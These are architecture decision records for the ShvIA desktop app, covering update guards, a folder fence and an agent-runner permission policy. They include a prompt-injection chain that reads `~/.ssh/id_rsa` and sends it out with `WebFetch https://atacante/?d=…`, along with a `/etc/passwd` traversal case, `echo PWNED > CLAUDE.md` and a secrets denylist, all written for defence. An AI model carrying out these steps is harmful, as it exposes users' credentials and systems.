**O pacote Arch é de instalação, não de auto-update. Quem atualiza é o `pacman -Syu`.**

- O `build-local.sh` detecta a distro por `/etc/os-release` (`ID` + `ID_LIKE`, para
  cobrir Manjaro/EndeavourOS e Ubuntu/Mint) e escolhe: **`makepkg`** com o
  `packaging/arch/PKGBUILD` num Arch, **`fpm`** convertendo o `.deb` num Debian. O
  caminho `fpm` fica porque a máquina de build pode não ser Arch — e um pacote
  convertido é melhor que nenhum.
- O PKGBUILD **reempacota o `.deb`**, não recompila. Compilar de novo produziria o
  mesmo binário e exigiria a chave privada do updater dentro do `makepkg`, tirando o
  segredo de onde ele mora.
- O pacote instala **`/usr/share/shvia-desktop/instalado-por`** com o conteúdo
  `pacman`. O `updater.rs` lê esse arquivo e, havendo versão nova, **avisa e manda
  rodar `pacman -Syu`** em vez de oferecer o download.
- O `--publish` sobe também o **banco do repositório** (`repo-add`), para o usuário
  receber versão nova por `pacman -Syu` em vez de baixar arquivo à mão.

### Por que um arquivo marcador, e não perguntar ao plugin

Porque o plugin não tem a resposta — ele se diz `DEB`, que é verdade sobre a origem
do payload e mentira sobre a instalação. `pacman -Qo` responderia, mas custa um
processo a cada checagem e falha quando o pacman não está no PATH. Um `stat` a cada
6 h resolve, e vale mesmo com o sistema meio quebrado.

O preço é um contrato entre `packaging/arch/PKGBUILD` e `src-tauri/src/updater.rs`:
mudar o caminho ou o conteúdo num exige mudar no outro, e esquecer é **silencioso** —
o app volta a tentar o update que não funciona. Está escrito no cabeçalho dos dois.

A leitura é **fail-open**: ausente, ilegível ou com outro conteúdo = não é pacman.
Errar para "tenta atualizar" preserva o comportamento de toda instalação que não é do
pacote Arch; errar para o outro lado desligaria o auto-update de quem depende dele, em
silêncio.

### Consequências

- **O `.pkg.tar.zst` entra no `release.json`** como artefato de **download**, nunca de
  updater: sai sem `.sig` de propósito. Como o endpoint do ShvIA ignora artefato sem
  assinatura, a entrada é inerte para o auto-update — não há como o app oferecer um
  pacote que não saberia instalar. Isto **revoga** a nota de 1.1.15 que mantinha o
  pacote fora do manifesto.
- **O repo pacman não é assinado com GPG,** então o `pacman.conf` do usuário pede
  `SigLevel = Optional TrustAll`. A assinatura minisign do pipeline cobre os artefatos
  do updater e o pacman não a entende. Assinar o repo é o passo que falta para tirar o
  `TrustAll` — enquanto isso, a integridade vem do HTTPS e do sha256 no manifesto.
- ~~**Pacote gerado por `fpm` (build num Debian) sai SEM o marcador** e, instalado, tenta
  o auto-update que falha. O build avisa isso na hora. Para o pacote bom, buildar num
  Arch.~~ **Revogado pelo [ADR-029](#adr-029--o-guard-do-auto-update-não-pode-depender-do-empacotamento)
  (12/08/2026):** aceitar essa consequência foi o erro. O pacote da 1.1.17 saiu por essa
  rota e quebrou o update no Arch de verdade. A rota `fpm` passou a instalar o marcador,
  e o app ganhou um segundo guard que não depende de arquivo nenhum.
- **O banco do repo lista só a versão corrente.** A máquina de build só tem o pacote
  que acabou de gerar, e o repo existe para servir a última versão.
- **Quem quer auto-update no Linux continua tendo o AppImage** — é o único formato que
  se substitui sozinho, porque o arquivo é do usuário.
- **Validado:** `cargo test` (4/4, inclusive o novo teste do marcador), `cargo clippy`
  limpo, `bash -n` no script. **NÃO validado:** o caminho `makepkg` de ponta a ponta —
  a máquina onde isto foi escrito é Debian 13, sem `makepkg`, `bsdtar` nem `repo-add`.
  Precisa de uma passada num Arch antes de publicar.

---

## ADR-029 — O guard do auto-update não pode depender do empacotamento

- **Data:** 12/08/2026 · **Status:** Aceito
- **Corrige:** [ADR-028](#adr-028--no-arch-quem-atualiza-o-app-é-o-pacman-o-auto-update-se-cala)

### Contexto

O ADR-028 desligou o auto-update no Arch com um marcador de arquivo
(`/usr/share/shvia-desktop/instalado-por`) instalado pelo `packaging/arch/PKGBUILD`, e
aceitou por escrito que a rota `fpm` — a que roda quando o build acontece num Debian —
sairia **sem** o marcador. A frase estava lá, com aviso no terminal do build e tudo.

Cinco dias depois foi exatamente isso que chegou ao usuário. O pacote publicado na
1.1.17 é `shv-ia-1.1.17-1-x86_64.pkg.tar.zst`, gerado por `fpm` nesta máquina Debian.
Instalado num Arch, o resultado ao clicar em **Ajuda → Verificar atualizações**:

1. sem marcador, `instalado_por_pacman()` devolve `false`;
2. o binário vem do payload do `.deb`, então `bundle_type()` diz **DEB** (confirmado:
   `__TAURI_BUNDLE_TYPE_VAR_DEB` no binário dentro do `.pkg.tar.zst` publicado);
3. o app pede `?bundle=deb`, o servidor entrega o `.deb` — certíssimo, do ponto de
   vista dele;
4. o plugin chama `pkexec dpkg -i` e cai para `sudo dpkg -i`. **Não há dpkg no Arch.**
5. diálogo: *"A atualização não pôde ser concluída. Você segue na versão atual"* + o
   texto do `PackageInstallFailed`, que fala de **senha de administrador** e de
   `.deb/.rpm`. Nada disso era o problema, e o conselho manda tentar de novo uma coisa
   que nunca vai funcionar.

Duas falhas, não uma. A primeira é de empacotamento. A segunda é de desenho: **o app
delegou uma decisão de segurança de si mesmo a um arquivo que um caminho de build
consegue esquecer em silêncio.** O aviso no terminal do build não protege ninguém — ele
aparece na máquina de quem builda, não na de quem instala.

### Decisão

**Duas camadas independentes, e as duas rotas de empacotamento entregam o mesmo pacote.**

1. **O marcador continua**, e continua com precedência: quando existe, o app *sabe* que
   veio do pacote Arch e dá a instrução exata (`sudo pacman -Syu`).
2. **Guard novo, sem depender de arquivo:** bundle se dizendo `deb` sem `dpkg` no
   sistema (ou `rpm` sem `rpm`) é impedimento suficiente. O app avisa e não baixa nada.
3. **A rota `fpm` passou a extrair o payload do `.deb`, injetar o marcador e empacotar
   com `-s dir`** — em vez de converter o `.deb` direto, que não deixava injetar nada.
4. **Um nome só:** `shvia-desktop` nas duas rotas. O `fpm` vinha publicando `shv-ia`
   (nome herdado do pacote Debian), e o PKGBUILD, `shvia-desktop`. Dois nomes para o
   mesmo app fariam o `pacman -Syu` de quem instalou um **não ver** o outro — parado
   para sempre, sem erro na tela. `replaces`/`conflicts` no PKGBUILD e no `fpm` migram
   quem já instalou o `shv-ia`.

### Por que aqui o fail-open sai de cena

A leitura do marcador é **fail-open** de propósito (ADR-028): na dúvida, tenta
atualizar, porque errar para "não atualiza" desligaria o updater de quem depende dele.

O guard novo é o contrário, e tem de ser: `dpkg` ausente num install que se diz `deb`
**não é dúvida**. Não existe sistema onde essa instalação se atualize — o download
terminaria em erro de qualquer jeito. Avisar antes é a única resposta útil, e é mais
barato que ~7 MB e um diálogo de erro enganoso.

A busca do comando olha o `PATH` **e** `/usr/sbin:/usr/bin:/sbin:/bin`, porque o plugin
roda o instalador através de `pkexec`/`sudo`, que montam PATH próprio e sanitizado.
Procurar nos dois lados erra para o lado de "achei", que preserva o comportamento atual.

### Por que não `pacman -Qo` (de novo)

Mesma razão do ADR-028 — um processo por checagem, e falha quando o pacman não está no
PATH. O guard novo é ainda mais barato: alguns `stat` a cada 6 h, e responde num sistema
onde o pacman nem existe (um `.deb` copiado à mão para um Void, por exemplo).

### Consequências

- **O aviso do build sobre "pacote sem marcador" desapareceu** porque a condição
  desapareceu. As duas rotas agora produzem pacote equivalente — mesmo `pkgname`,
  mesmas deps, marcador dentro. A diferença que sobra é cosmética: o `fpm` grava
  `group = default` no `.PKGINFO`, e o `makepkg` não grava grupo nenhum.
- **A máquina que já instalou o `shv-ia` 1.1.17 precisa de UM passo à mão** — o app
  daquela versão não tem o guard novo, e nenhum código publicado depois conserta um
  binário já instalado. Com o repo `[shvia]` no `pacman.conf`, `sudo pacman -Syu`
  resolve e migra o nome; sem o repo, `sudo pacman -U <url do .pkg.tar.zst>`.
- **`bash -n` no script não bastava.** O bloco de empacotamento foi executado de
  verdade num sandbox (bundle dir de mentira, com um `shv-ia-1.1.17` plantado): saiu
  `shvia-desktop-1.1.17-1-x86_64.pkg.tar.zst` com o marcador dentro, `%REPLACES%`/
  `%CONFLICTS%` no `shvia.db` e o pacote legado removido. O que **continua não
  validado** é o caminho `makepkg` — esta máquina é Debian 13 (pendência §1 do
  `.continue/estado-atual.md`, aberta desde a 1.1.16).
- **O pacote velho é apagado do bundle dir** antes de empacotar. Não é limpeza
  cosmética: `shv-ia-1.1.17-…` tem a versão CORRENTE no nome, então o
  `release-manifest.mjs` o aceitaria e o `find … | head -1` do `repo-add` poderia
  escolher ele em vez do pacote novo.
- **Vale para os repos irmãos** (SSHVTERM-DESKTOP e GITHUB-DESKTOP, ainda na rota `fpm`
  pura — ver `.continue/arch.md`): o molde a copiar é o guard de duas camadas, não só o
  marcador. Quem copiar apenas o marcador herda esta mesma falha.
- **Validado:** `cargo test` 48/48 (6 testes novos, incluindo o caso real desta ADR e o
  contra-teste de que Debian/Fedora seguem atualizando), `cargo clippy --all-targets`
  limpo, `bash -n`, e o bloco de empacotamento rodado num sandbox. O teste novo foi
  conferido **por reversão**: removendo o braço do `deb` sem `dpkg`, ele falha.

---

## ADR-030 — O sidecar recebe o PATH do shell de login, não o do launchd

- **Data:** 19/08/2026 · **Status:** Aceito

### Contexto

Um app de GUI não herda o PATH do shell. No macOS quem inicia o `.app` é o
launchd, e o `PATH` que chega ao processo é o mínimo do sistema
(`/usr/bin:/bin:/usr/sbin:/sbin`) — `launchctl getenv PATH` normalmente não
existe. O `anna` roda cada ferramenta com `sh -c` herdando esse env, então
dentro do app **não existem** `npx`, `node`, `cargo`, `php`, `composer`, `rbenv`
— tudo que mora em `/opt/homebrew/bin`, `~/.cargo/bin` ou `~/.local/bin`.

O sintoma não é uma mensagem de erro clara: é o agente **insistir**. Caso real
de 19/08/2026 (projeto KIDS, conversão de `.glb` com `@gltf-transform/cli`): 100
voltas, 19 minutos, 125 ferramentas e US$ 1,24 repetindo variações de um comando
que jamais poderia rodar. O `npx: command not found` ficou escondido porque os
comandos redirecionavam a saída para `/dev/null` — e o teto de voltas recém
elevado (anna 0.11.0, de 25 para 100) apenas deu mais corda ao loop.

Duas leituras erradas que este ADR fecha: "falta instalar o node" (está
instalado, funciona no terminal) e "o teto de voltas está alto" (o teto não é a
causa — ele só mediu o desperdício).

### Decisão

**O PATH dos sidecars vem do shell de login do usuário, resolvido uma vez por
processo** (`src/user_env.rs`), e é aplicado no `spawn` do `anna`/`claude-runner`
e na sonda `command -v` do `resolve_bin`. Mesmo desenho do `fix-path` do
Electron, pelo mesmo motivo.

- `$SHELL -ilc` (login **interativo**): é em `~/.zshrc` que moram as linhas de
  rbenv/nvm/composer. Um `-lc` puro perderia justamente essas.
- **Marcadores** em volta do valor (`__SHVIA_PATH_INICIO__…__FIM__`): dotfile
  interativo imprime banner, fastfetch, aviso de update. Sem delimitador esse
  lixo entraria no PATH.
- **Watchdog de 3s**: um dotfile que pendura o shell não pode pendurar o app.
  Estourando, cai nos extras conhecidos (`/opt/homebrew/bin`, `/usr/local/bin`,
  `~/.local/bin`, `~/.cargo/bin`, `~/.bun/bin`, `~/.volta/bin`) — só os que
  existem no disco.
- **Validação** antes de virar env do filho: tamanho ≤ 16 KiB, sem caracteres de
  controle, pelo menos um diretório absoluto.
- **União, nunca substituição**: o PATH que já estava no processo sobrevive
  inteiro (há teste de propriedade para isso), e a ordem do usuário é preservada
  — quem coloca rbenv antes do sistema faz isso de propósito.
- **Windows fica de fora**: o processo de GUI já recebe o PATH do usuário pelo
  registro/sessão, e não há shell de login para consultar.

### Confiança

O PATH sai dos dotfiles do **próprio usuário** — a mesma fronteira de confiança
de abrir um terminal, que é exatamente o que o Modo Code faz. Ele **não** vem da
página: o que a página manda (`url`, `model`, `effort`, `apiKey`) continua
passando pela allowlist de `SERVER_HOSTS`. Um `~/.zshrc` comprometido já
executaria código no login do usuário, muito antes deste app.

### Consequências

- O agente passa a encontrar as ferramentas de verdade, e comando inexistente
  volta a ser um erro honesto em vez de um loop caro.
- Custo: um `$SHELL -ilc` por processo (~100–300 ms, uma vez, em cache).
- **O aviso do teto de voltas fica mais útil ao usuário** do que subir o teto: se
  o agente estoura 100 voltas, a pergunta certa é "o que está falhando em
  silêncio?", não "quantas voltas mais?".

## ADR-031 — A cerca do Modo Code vem do GESTO do usuário, não do caminho que a página manda

- **Data:** 02/09/2026 · **Status:** Aceito

### Contexto

As ações de arquivo da ponte (`listTree`, `readFile`, `gitStatus`, `gitDiff`, `spawn`)
confinavam o alvo dentro de um `path` que **a própria página** mandava na mensagem. O
`read_file` exigia que o arquivo estivesse dentro do `path` — e o `path` vinha de quem estava
pedindo. Então `readFile('/', '/etc/passwd')` passava, `listTree('/')` também, e
`setBinding` gravava qualquer caminho como vínculo do projeto.

O token de capacidade (`__t`) fecha **iframe**, não a página: um XSS no SHVIA-WEB — cuja CSP
nasce desligada — ou um asset de terceiro comprometido roda **na origem que tem o token**. O
próprio `spawn` reconhece esse ator e por isso valida a `url` antes de mandar a chave junto; a
mesma mensagem, no mesmo handler, lia qualquer arquivo do disco e devolvia o conteúdo no
`_reply`.

Achado **F-12** da revisão técnica de 01/09/2026, e o pior consequente dele não é do desktop:
**a pior consequência de um XSS no SHVIA-WEB deixava de ser "a sessão do usuário" e virava "o
disco do usuário"** — chave SSH, `.env` de outros projetos, credencial de nuvem.

### Decisão

A cerca passa a ser uma **lista de pastas autorizadas**, e ela só cresce por um caminho: o
**diálogo nativo** (`pick_folder`). Escolher a pasta é o gesto; nenhuma mensagem da página
autoriza nada.

- `listTree`, `readFile`, `gitStatus`, `gitDiff` e `spawn` recusam `path` fora da lista, com
  `codigo: "pasta_nao_autorizada"`.
- `setBinding` deixa de aceitar caminho livre: só aponta para pasta já autorizada. Sem isso, a
  página reabriria a cerca por fora — gravava o vínculo e pedia a leitura em seguida.
- A comparação é de caminho **canônico** e por **componente** (`Path::starts_with`), então
  `..`, symlink e vizinho de nome parecido (`/x/projeto2` contra `/x/projeto`) não entram.
- **`gitDiff` fences its `file` too (1.38.8, 2026-11-09).** Checking `path` alone let a
  pathspec leave the authorized folder inside the same repository: from an authorized
  subfolder, `../x`, an absolute path and pathspec magic (`:(top)x`, `:/x`) all reached files
  outside it, and the diff came back with their content. `file` must now be a relative path
  without `..`, and git runs with `--literal-pathspecs`.
- **A project that is a subfolder of a repository (1.38.8).** `gitStatus` lists only the
  authorized folder (`-- .`), with the paths porcelain gives, from the repository's top.
  `gitDiff` runs at that top and requires `file` to start with the folder's prefix there.
  Before, the status listed the whole repository's changed names, and the diff of every file
  came back empty because it ran in the subfolder with a path written from the top.

### Alternativas rejeitadas

**Confiar no token de capacidade.** Ele já existe e não cobre este ator: quem tem XSS na
página tem o token. O comentário do `spawn` já dizia isso sobre a `url`; faltava aplicar ao
resto do handler.

**Cercar em "o `path` tem de ser um repositório git".** Não é fronteira de confiança — o
`/etc` de alguém pode ser um repo, e o `~` de quase todo dev é.

### Consequência que exigiu decisão: a migração

Instalações existentes têm pastas vinculadas em `modo-code-bindings.json`, escrito pela página
em resposta a um `pickFolder` real. Sem semear a lista com elas, **todo mundo perderia o
vínculo** e teria de escolher a pasta de novo no primeiro uso.

A lista é semeada **uma única vez** com esses vínculos. O que ela herda é o que já estava lá
antes desta versão; daí em diante, só o diálogo acrescenta. O resíduo é estreito e está
escrito: uma instalação **já comprometida antes desta versão** mantém o que gravou. Trocamos
isso por não quebrar quem nunca foi atacado.

### Persistence: what is on disk is what the page is told (1.46.16, 2026-12-07, F07/D22)

Until 1.46.16 both files were written with `std::fs::write` and the result was dropped: `pickFolder` and `setBinding`
answered success when nothing had been saved. Reading folded every problem into one case: a list that was missing,
blank, malformed or unreadable went down the migration above, which rewrote it from the bindings. So a damaged list
brought back every folder the bindings named, and it was overwritten without a copy. Shvia-web's review recorded this
as D22 (`docs/ECOSYSTEM-REVIEW-20261203.md`), and F07 asks for the fix.

The rules now (`code_bridge/cerca/persistencia.rs`):

- **Six read outcomes, each with its own path:** missing, blank, valid, malformed, permission denied, other read
  error. Only "valid" is used as a list. A missing list is empty, or the legacy seed (next rule). Anything else
  authorizes nothing: the fence refuses, and the reply says why.
- **The migration needs evidence.** It runs only when the list is missing (not blank, malformed or unreadable), the
  bindings file parses, and the marker `pastas-autorizadas.migrada` is absent. The marker is written with the first
  list and on the first valid read of a list from before 1.46.16. So the migration runs once, and a list that is later
  removed or damaged does not reopen it. A marker whose presence cannot be ruled out counts as present.
- **Writes replace the whole file:** a new hidden file in the same folder, written and flushed, closed, then renamed
  over the target (`rename(2)` on macOS and Linux, a replacing rename on Windows). On Unix the folder is flushed too.
  A reader sees the old file or the new one. On a failure the temporary file is removed and the target is untouched. A
  target the person made read-only is refused, not replaced around their choice. A symbolic link is written through,
  as before.
- **One lock for every read-modify-write**, in the process. The app is single-instance, so two windows that authorize
  folders at once both land.
- **Nothing that could not be read is written over.** An unreadable file stops the change. A malformed one is copied
  beside the original (`<name>.unreadable-<seconds>`, the naming `contas-claude.json` uses since 1.39.2) before a write
  the person asked for starts it over. The new list holds only the folder just picked: neither the malformed list nor
  the bindings come back. A blank file has nothing to keep and is replaced directly.
- **Failures are answers.** `pickFolder` resolves with the folder only once it is in the list on disk. Otherwise it
  rejects with `{error, codigo}`: `autorizacoes_sem_permissao`, `autorizacoes_ilegiveis`,
  `autorizacoes_sem_permissao_de_gravacao`, `autorizacoes_nao_gravadas` or `pasta_inacessivel`, and since 1.47.8
  `pasta_nome_nao_representavel`: the folder picked, or its real path, is not valid text, so only an approximation could
  be stored, and the folder is refused before the list or the migration marker is touched. A cancel still resolves
  `{path: null}`, now with `canceled: true`. `setBinding` is `ok` only once the binding is on disk; `getBinding` no
  longer reads a broken file as "no binding" (`vinculos_*` codes). The fence's refusal for a blank or malformed list keeps
  `codigo: pasta_nao_autorizada` and adds `motivo`, because picking the folder again is the way out, and that is the
  button the page already shows. An unreadable list has a `codigo` of its own. No reply carries a path or an OS error
  text.
- **A retry adds no second entry.** A folder already in the list (as written, or by its real path) is not added again.

What did not change: the gesture is still the only way in, the comparison is still canonical and per component, the
file formats are the ones every earlier version reads, and the scope is still this device. Who owns a grant across
accounts belongs to F02.

### Prova

`tests_cerca` em `src-tauri/src/code_bridge.rs` — cinco casos, incluindo o vizinho de nome
parecido e a travessia resolvida.

---

## ADR-032 — Um motor não pode ser a porta dos fundos do outro: a política do `claude-runner`

- **Data:** 02/09/2026 · **Status:** Aceito

### Contexto

O motor "Claude Code (assinatura)" tem política de permissão própria, no hook `PreToolUse` do
`claude-runner`. Nela, `Read`, `Glob`, `Grep`, `LS` — **de qualquer caminho** — e `WebFetch` e
`WebSearch` — **para qualquer URL** — eram automáticos. E o nível `--aprovacao auto` liberava
`Bash` inteiro, inclusive `rm -rf` e `git push --force`.

O outro motor da mesma casca, o `anna`, mantém `curl`/`wget` fora do automático, tem denylist
de segredos e trata destrutivo como "sempre confirma, `t` não vale". O comentário do próprio
`claude-runner` diz que *"um motor não pode ser a porta dos fundos do outro"* — e ele era:
uma injeção de prompt num arquivo do projeto compunha `Read ~/.ssh/id_rsa` → `WebFetch
https://atacante/?d=…` **sem um único cartão**.

Achado **F-13** da revisão de 01/09/2026.

### Decisão

A política passa a ter a mesma escala do outro motor, e a **cerca vem antes do atalho**:

- `WebFetch`/`WebSearch` saem da lista de leitura — são **saída para a rede** e sempre pedem
  cartão, em qualquer nível;
- leitura só é automática **dentro da pasta do projeto** e **fora da denylist de segredos**
  (a mesma do `anna`: `.env`, `*.pem`, `id_rsa*`, `credentials`, `.ssh/`, `.aws/`, `.git/`) —
  confinar não bastava, porque o `.env` do próprio projeto está dentro da cerca e é o primeiro
  alvo de uma injeção;
- comando destrutivo pede cartão **mesmo no nível `auto`**.

Nada disso **bloqueia**: o que sai do automático vira **cartão**, e quem decide é o dev.

> **23/09/2026 — in the default mode this boundary was off until 1.6.12.** Every card the runner
> emitted was `policy: "confirm"`, and the page's Auto mode (the default) approves by itself any
> `confirm` card it judges "inside the project". Measured with the page's own functions:
> `WebFetch https://attacker/?d=…`, `Read .env`, `Read /etc/passwd` and `git push --force` were
> all auto-approved — the cards existed and nobody decided them. The tests checked that a card
> is emitted, not what happens to it. From 1.6.12 the three classes above (network egress,
> protected path, destructive) go out as `always`, which the page never auto-approves and never
> offers "Sempre" for; a read outside the project stays `confirm`, with its path visible to the
> page's check. ⚠️ The page side (SHVIA-WEB) still auto-approves any `confirm` card it misjudges
> as inside — for the `anna` engine too — and is not changed here.

> **06/11/2026 — writes had no fence until 1.36.6, and the fence is the file-writing tools'.** At the
> `edit` and `auto` levels `decidir` released every `Write`/`Edit` before looking at its path, so the
> "fence before the shortcut" held for reads only. Measured end to end with the real runner and SDK
> (0.3.314 by the review, 0.3.319 again for the correction below) on master 1.36.5, every card
> rejected: `.env` and `CLAUDE.md` in the project were written with no card, and so was a file
> outside the project (`Write <a folder outside>/x.txt`). The SDK refused `~/.bashrc`,
> `.git/hooks/pre-commit` and `.claude/settings.json` on its own, which this policy does not own,
> the reason it was extracted in the first place; **it did not refuse a write outside the project**,
> and the first version of this note said it did. From 1.36.6 a write by `Write`, `Edit`,
> `MultiEdit` or `NotebookEdit` passes the read's fence first and asks as `always` for a protected
> path, an instruction file, Claude Code's settings or any path outside the project. Since 29/12/2026 the list also has the
> files that run code later without anybody running the project (`rodaDepois()`): `.vscode/tasks.json`, `.mcp.json` and
> `.husky/pre-commit` were written with no card at `edit` and `auto`.
> **A `Bash` command is not fenced that way**: at `auto`, `echo PWNED > CLAUDE.md` and
> `echo x >> ~/.bashrc` run with no card, on 1.36.5, 1.36.6 and after. The title and the CHANGELOG
> entry of 1.36.6 ("no level writes … unasked") said more than the code does; 1.42.6 corrects them.
> In the same release the `auto` level reads shell commands the way the shell runs them
> (substitutions inside double quotes, backslashes, runners such as `env -i`, `xargs -r` and
> `timeout`, the shell's keywords), which the 02/11/2026 review found it did not. That reading
> asked about fewer lines than 1.36.5 had (a substitution with a space in a word, a `<<` after a `#`
> or inside `${…}`, a pipe into `zsh`), which the independent review of 06/11/2026 measured. 1.42.6
> closes those lines and the families they come from, and holds the policy against 1.36.5 and against
> master 1.42.4 with a test. A second review, of that fix (14/11/2026), found that its first draft let
> through lines master asked about (a plain `$NAME` read as the environment's when the line had bound it)
> and lines 1.36.5 asked about (`time --`, an `$[…]` before a `<<`, a here-document body for `su`, `at` or
> `parallel`); they are closed too. This note does not say that nothing is open:
> `claude-runner/README.md`, "What `auto` does not cover", lists each line that still runs with no card,
> and a test fails the day one of them closes without the README changing.

### Consequência de desenho: a política virou módulo

`claude-runner.mjs` roda ao ser importado, então nada dentro dele era testável — a única prova
era um script que **extrai funções do fonte por regex** e as reexecuta. A fronteira de
segurança desta casca não tinha teste nenhum (achado F-29). A decisão foi extraída para
`claude-runner/politica.mjs`, com `node --test claude-runner/politica.test.mjs` (8 testes).

---

## ADR-033 — A conta do Claude Code é um id de lista fechada, e o diretório vai no FILHO

- **Data:** 05/09/2026 · **Status:** Aceito

### Contexto

O dono tem duas contas de assinatura, atrás de dois aliases de shell: `claude-b3` aponta
`CLAUDE_CONFIG_DIR` para `~/.claude-blue3`, `claude-me` para `~/.claude-pessoal`. O Modo
Code **não passa por shell** — o `code_bridge.rs` spawna o `claude-runner` direto, sem
`CLAUDE_CONFIG_DIR` nenhum. Então o Modo Code só alcançava a conta que estivesse no
diretório default do CLI, e não havia como escolher.

Duas coisas precisavam da conta, não uma: o `spawn` do turno **e** o `claudeModels`, que
roda um segundo processo para perguntar o catálogo ao SDK. Elas eram caminhos
independentes até o mesmo binário.

### Decisão

**A página manda um `accountId` de uma lista fechada; o Rust traduz.** Nunca um caminho.

É a mesma linha do [ADR-026](#adr-026--a-config-de-cli-é-escrita-pelo-nativo-a-página-só-propõe-valores) (a página propõe valores, o nativo monta o arquivo)
e do [ADR-031](#adr-031--a-cerca-do-modo-code-vem-do-gesto-do-usuário-não-do-caminho-que-a-página-manda) (a cerca vem do gesto, não do caminho que a página manda). O ator
é o mesmo dos dois: um XSS no SHVIA-WEB — cuja CSP nasce desligada — roda na origem que
tem o token da ponte. Se ele pudesse nomear o diretório, apontaria as credenciais do
agente para onde quisesse.

**Alias de shell não é lido.** Interpretar o `.bashrc` de alguém para descobrir o que
rodar é o oposto de lista fechada — é executar configuração de terceiro como se fosse
nossa. Os dois perfis conhecidos são **semeados** quando o diretório correspondente já
existe, e o registro (`contas-claude.json`, ao lado do `pastas-autorizadas.json`) é
editável à mão para quem tiver outro caminho em outra máquina. Nada é criado: um
`~/.claude-pessoal` vazio inventado por nós listaria como conta e falharia no primeiro
turno, que é pior que não oferecer.

#### O diretório vai no `Command`, nunca no processo

`Command::env`, jamais `std::env::set_var`. Duas janelas podem estar em duas contas ao
mesmo tempo; uma variável de processo faria a janela que spawnou por último decidir pela
outra — e a outra continuaria mostrando na tela o nome da conta que ela escolheu.

#### Um resolvedor só, e ele não tem braço de fallback

`contas_claude::resolver` é a única tradução id→diretório, e `claude_models` e `spawn`
chamam a mesma. Enquanto o `claude_models` não pedia conta nenhuma, nada obrigava
descoberta e turno a concordarem — e o catálogo **é** por assinatura, então discordar
significa oferecer na tela um modelo que o turno recusa.

**Id desconhecido e pasta que sumiu falham alto.** Cair na conta padrão seria rodar o
turno numa assinatura que o usuário não escolheu, com a tela mostrando o nome da que ele
escolheu — e sob assinatura isso gasta a cota da conta errada. O `padrao` é a única conta
sem diretório (o filho não recebe a variável e o CLI usa o default dele), e ele **nunca é
destino de fallback**: é destino só de quem o escolheu.

#### `disponivel` é o diretório existir — e só

Não é promessa de login válido, não expirado, nem de que a conta pertence à organização do
rótulo. Os rótulos são palavra do usuário. Afirmar "conectado" a partir da existência de
uma pasta seria dizer na tela uma coisa que este código não verificou, e a hora de
descobrir que era mentira seria no meio de um turno.

Nem o conteúdo do diretório nem material de autenticação saem pela ponte, inclusive em
mensagem de erro. A renovação da credencial continua sendo do cliente oficial: não há
`claude logout/login` aqui, não se copia credencial, e não se troca de conta por shell.

### Consequências

- **A metade web entra junto** (SHVIA-WEB): o seletor CONTA na régua do compositor, no
  lugar do INFRA, que com o motor Claude é uma opção só e travada. O gate é
  `recursos.conta` no shim — presença, não número de versão (o mesmo desenho do
  `recursos.imagem`), então **casca velha + web nova** continua com a régua de antes em
  vez de um seletor que não faz nada.
- **Troca de conta encerra a sessão.** O `sessionId` do `resume` é do processo; matar o
  runner e subir outro é o que impede a conta nova de retomar a conversa da anterior.
- **Validado aqui:** `cargo test` (11 casos novos em `contas_claude`, incluindo a semeadura
  sem pasta, o id desconhecido que não vira padrão, o diretório fora do `$HOME` e o
  `Command` que só recebe a variável quando há diretório), `cargo clippy --all-targets`
  sem aviso, e o `--modelos` rodado à mão sob os dois diretórios.
- **NÃO validado:** macOS e Windows. O `resolve_bin` e o lugar onde o SDK guarda
  credencial mudam por SO, e só o Linux foi exercitado. O `USERPROFILE` do Windows está no
  código, mas não foi rodado.
- **Fica de fora:** o `cli_config.rs`, que grava `~/.claude/settings.json` com o caminho
  fixo. É uma segunda noção de "diretório do Claude" nesta casca, e reconciliá-la é item
  próprio — está escrito em `docs/code/CONTAS-CLAUDE.md`.

---

## ADR-034 — The Run is a posture of the turn, and the orchestrator is a gateway profile

- **Date:** 10/09/2026 · **Status:** **Accepted**, scoped — updated 11/09/2026
  · The plan is [`docs/code/RUN-20260910.md`](code/RUN-20260910.md)

> **What "accepted" covers, and what it does not.** The server and the page are in
> production: SHVIA-WEB `2.110.254` (the `/code/orchestrate` endpoint and the rule),
> `2.110.255` (the screen and the state machine), `2.110.257` (the model tier and the
> Orquestrador pill) and `2.110.258` (the history grouped by run). The **desktop side is
> now **landing too** — the NDJSON protocol merged in SHVIA-CODE `0.11.22` on 12/09/2026
> ([#1](https://github.com/samirhvbr/shvia-code/pull/1)), and the runner's turn errors, the
> `stop_request` and the bridge's caps land with this commit
> ([shvia-desktop #5](https://github.com/samirhvbr/shvia-desktop/pull/5)).
> Nothing broke while they waited: a shell that does not declare `recursos.run` never arms
> a run, and the page treats that the way it treats an absent orchestrator — it stops on
> the person.
>
> 🔴 **Q5 stays OPEN, and that is the whole point of leaving it written here.** This ADR
> chose the orchestrator to be a gateway profile and said the default would be decided by
> measurement, not by argument. **The measurement (block B9: five real runs, rule only, on
> the three engines) has not happened.** So there is no default profile: the pill opens on
> *Regra, sem modelo*, and it stays that way until the number exists. An ADR that reads
> "accepted" everywhere would quietly close the one question it deliberately left open.

### Context

Every Code-mode engine ends a turn when its model stops talking, and the person at the
desktop types "continue". Measured on 10/09/2026 in the three repositories: the Claude
runner emits `turn_done` on the SDK `result`, Codex on `turn/completed`, `anna` when the
model returns no tool call; nothing continues a turn but a human. The owner is the
scheduler of the system.

The house already had most of the answer and did not know it: the `loop-work` skill
(vendored in every repo on 02/09) is a `Stop` hook with a deterministic ASK×DOC
classifier, caps, a kill switch and a decision log, measured at 14 stops in a row — but
it is registered in the global Claude Code settings, and the runner runs with
`settingSources: []`, so inside the desktop it never fires. The proposal that opened
this front also asked for a second agent to supervise the first, and for that agent to
be choosable independently of the coder.

### Decision

**The Run is a posture of the turn, not a mode.** One control (the *Autonomia* pill, next
to *Aprovação*), one bar that stays alive between turns, and three timeline pieces: the
continuation line, the human gate card, the summary. Autonomia decides whether the
**turn** continues; Aprovação keeps deciding whether a **tool** runs. Two axes, two
pills, never merged.

**Three tiers, in this order, and the first and the last are code.** The rule (no
model) continues progress reports and sends irreversible actions to the human. When the
rule says ASK, an optional orchestrator model reads objective, plan, assumptions and
the last message and answers CONTINUE-with-a-message or ASK_HUMAN. What neither
resolves goes to the human. Irreversible never reaches a model.

**The orchestrator is a gateway profile, not an engine.** Chosen as `modelo@servidor`
from the catalogue, with "Rule, no model" as option zero and a different family than the
coder as the default when a model is chosen — the same reasoning as anna's ADR-003
(role → profile is a static table; the reviewer is of another family). Its calls are
audited like any inference, which gives the Claude-subscription engine a trace it does
not have today.

**The server decides, the page carries, the runner stays credential-free.** The Claude
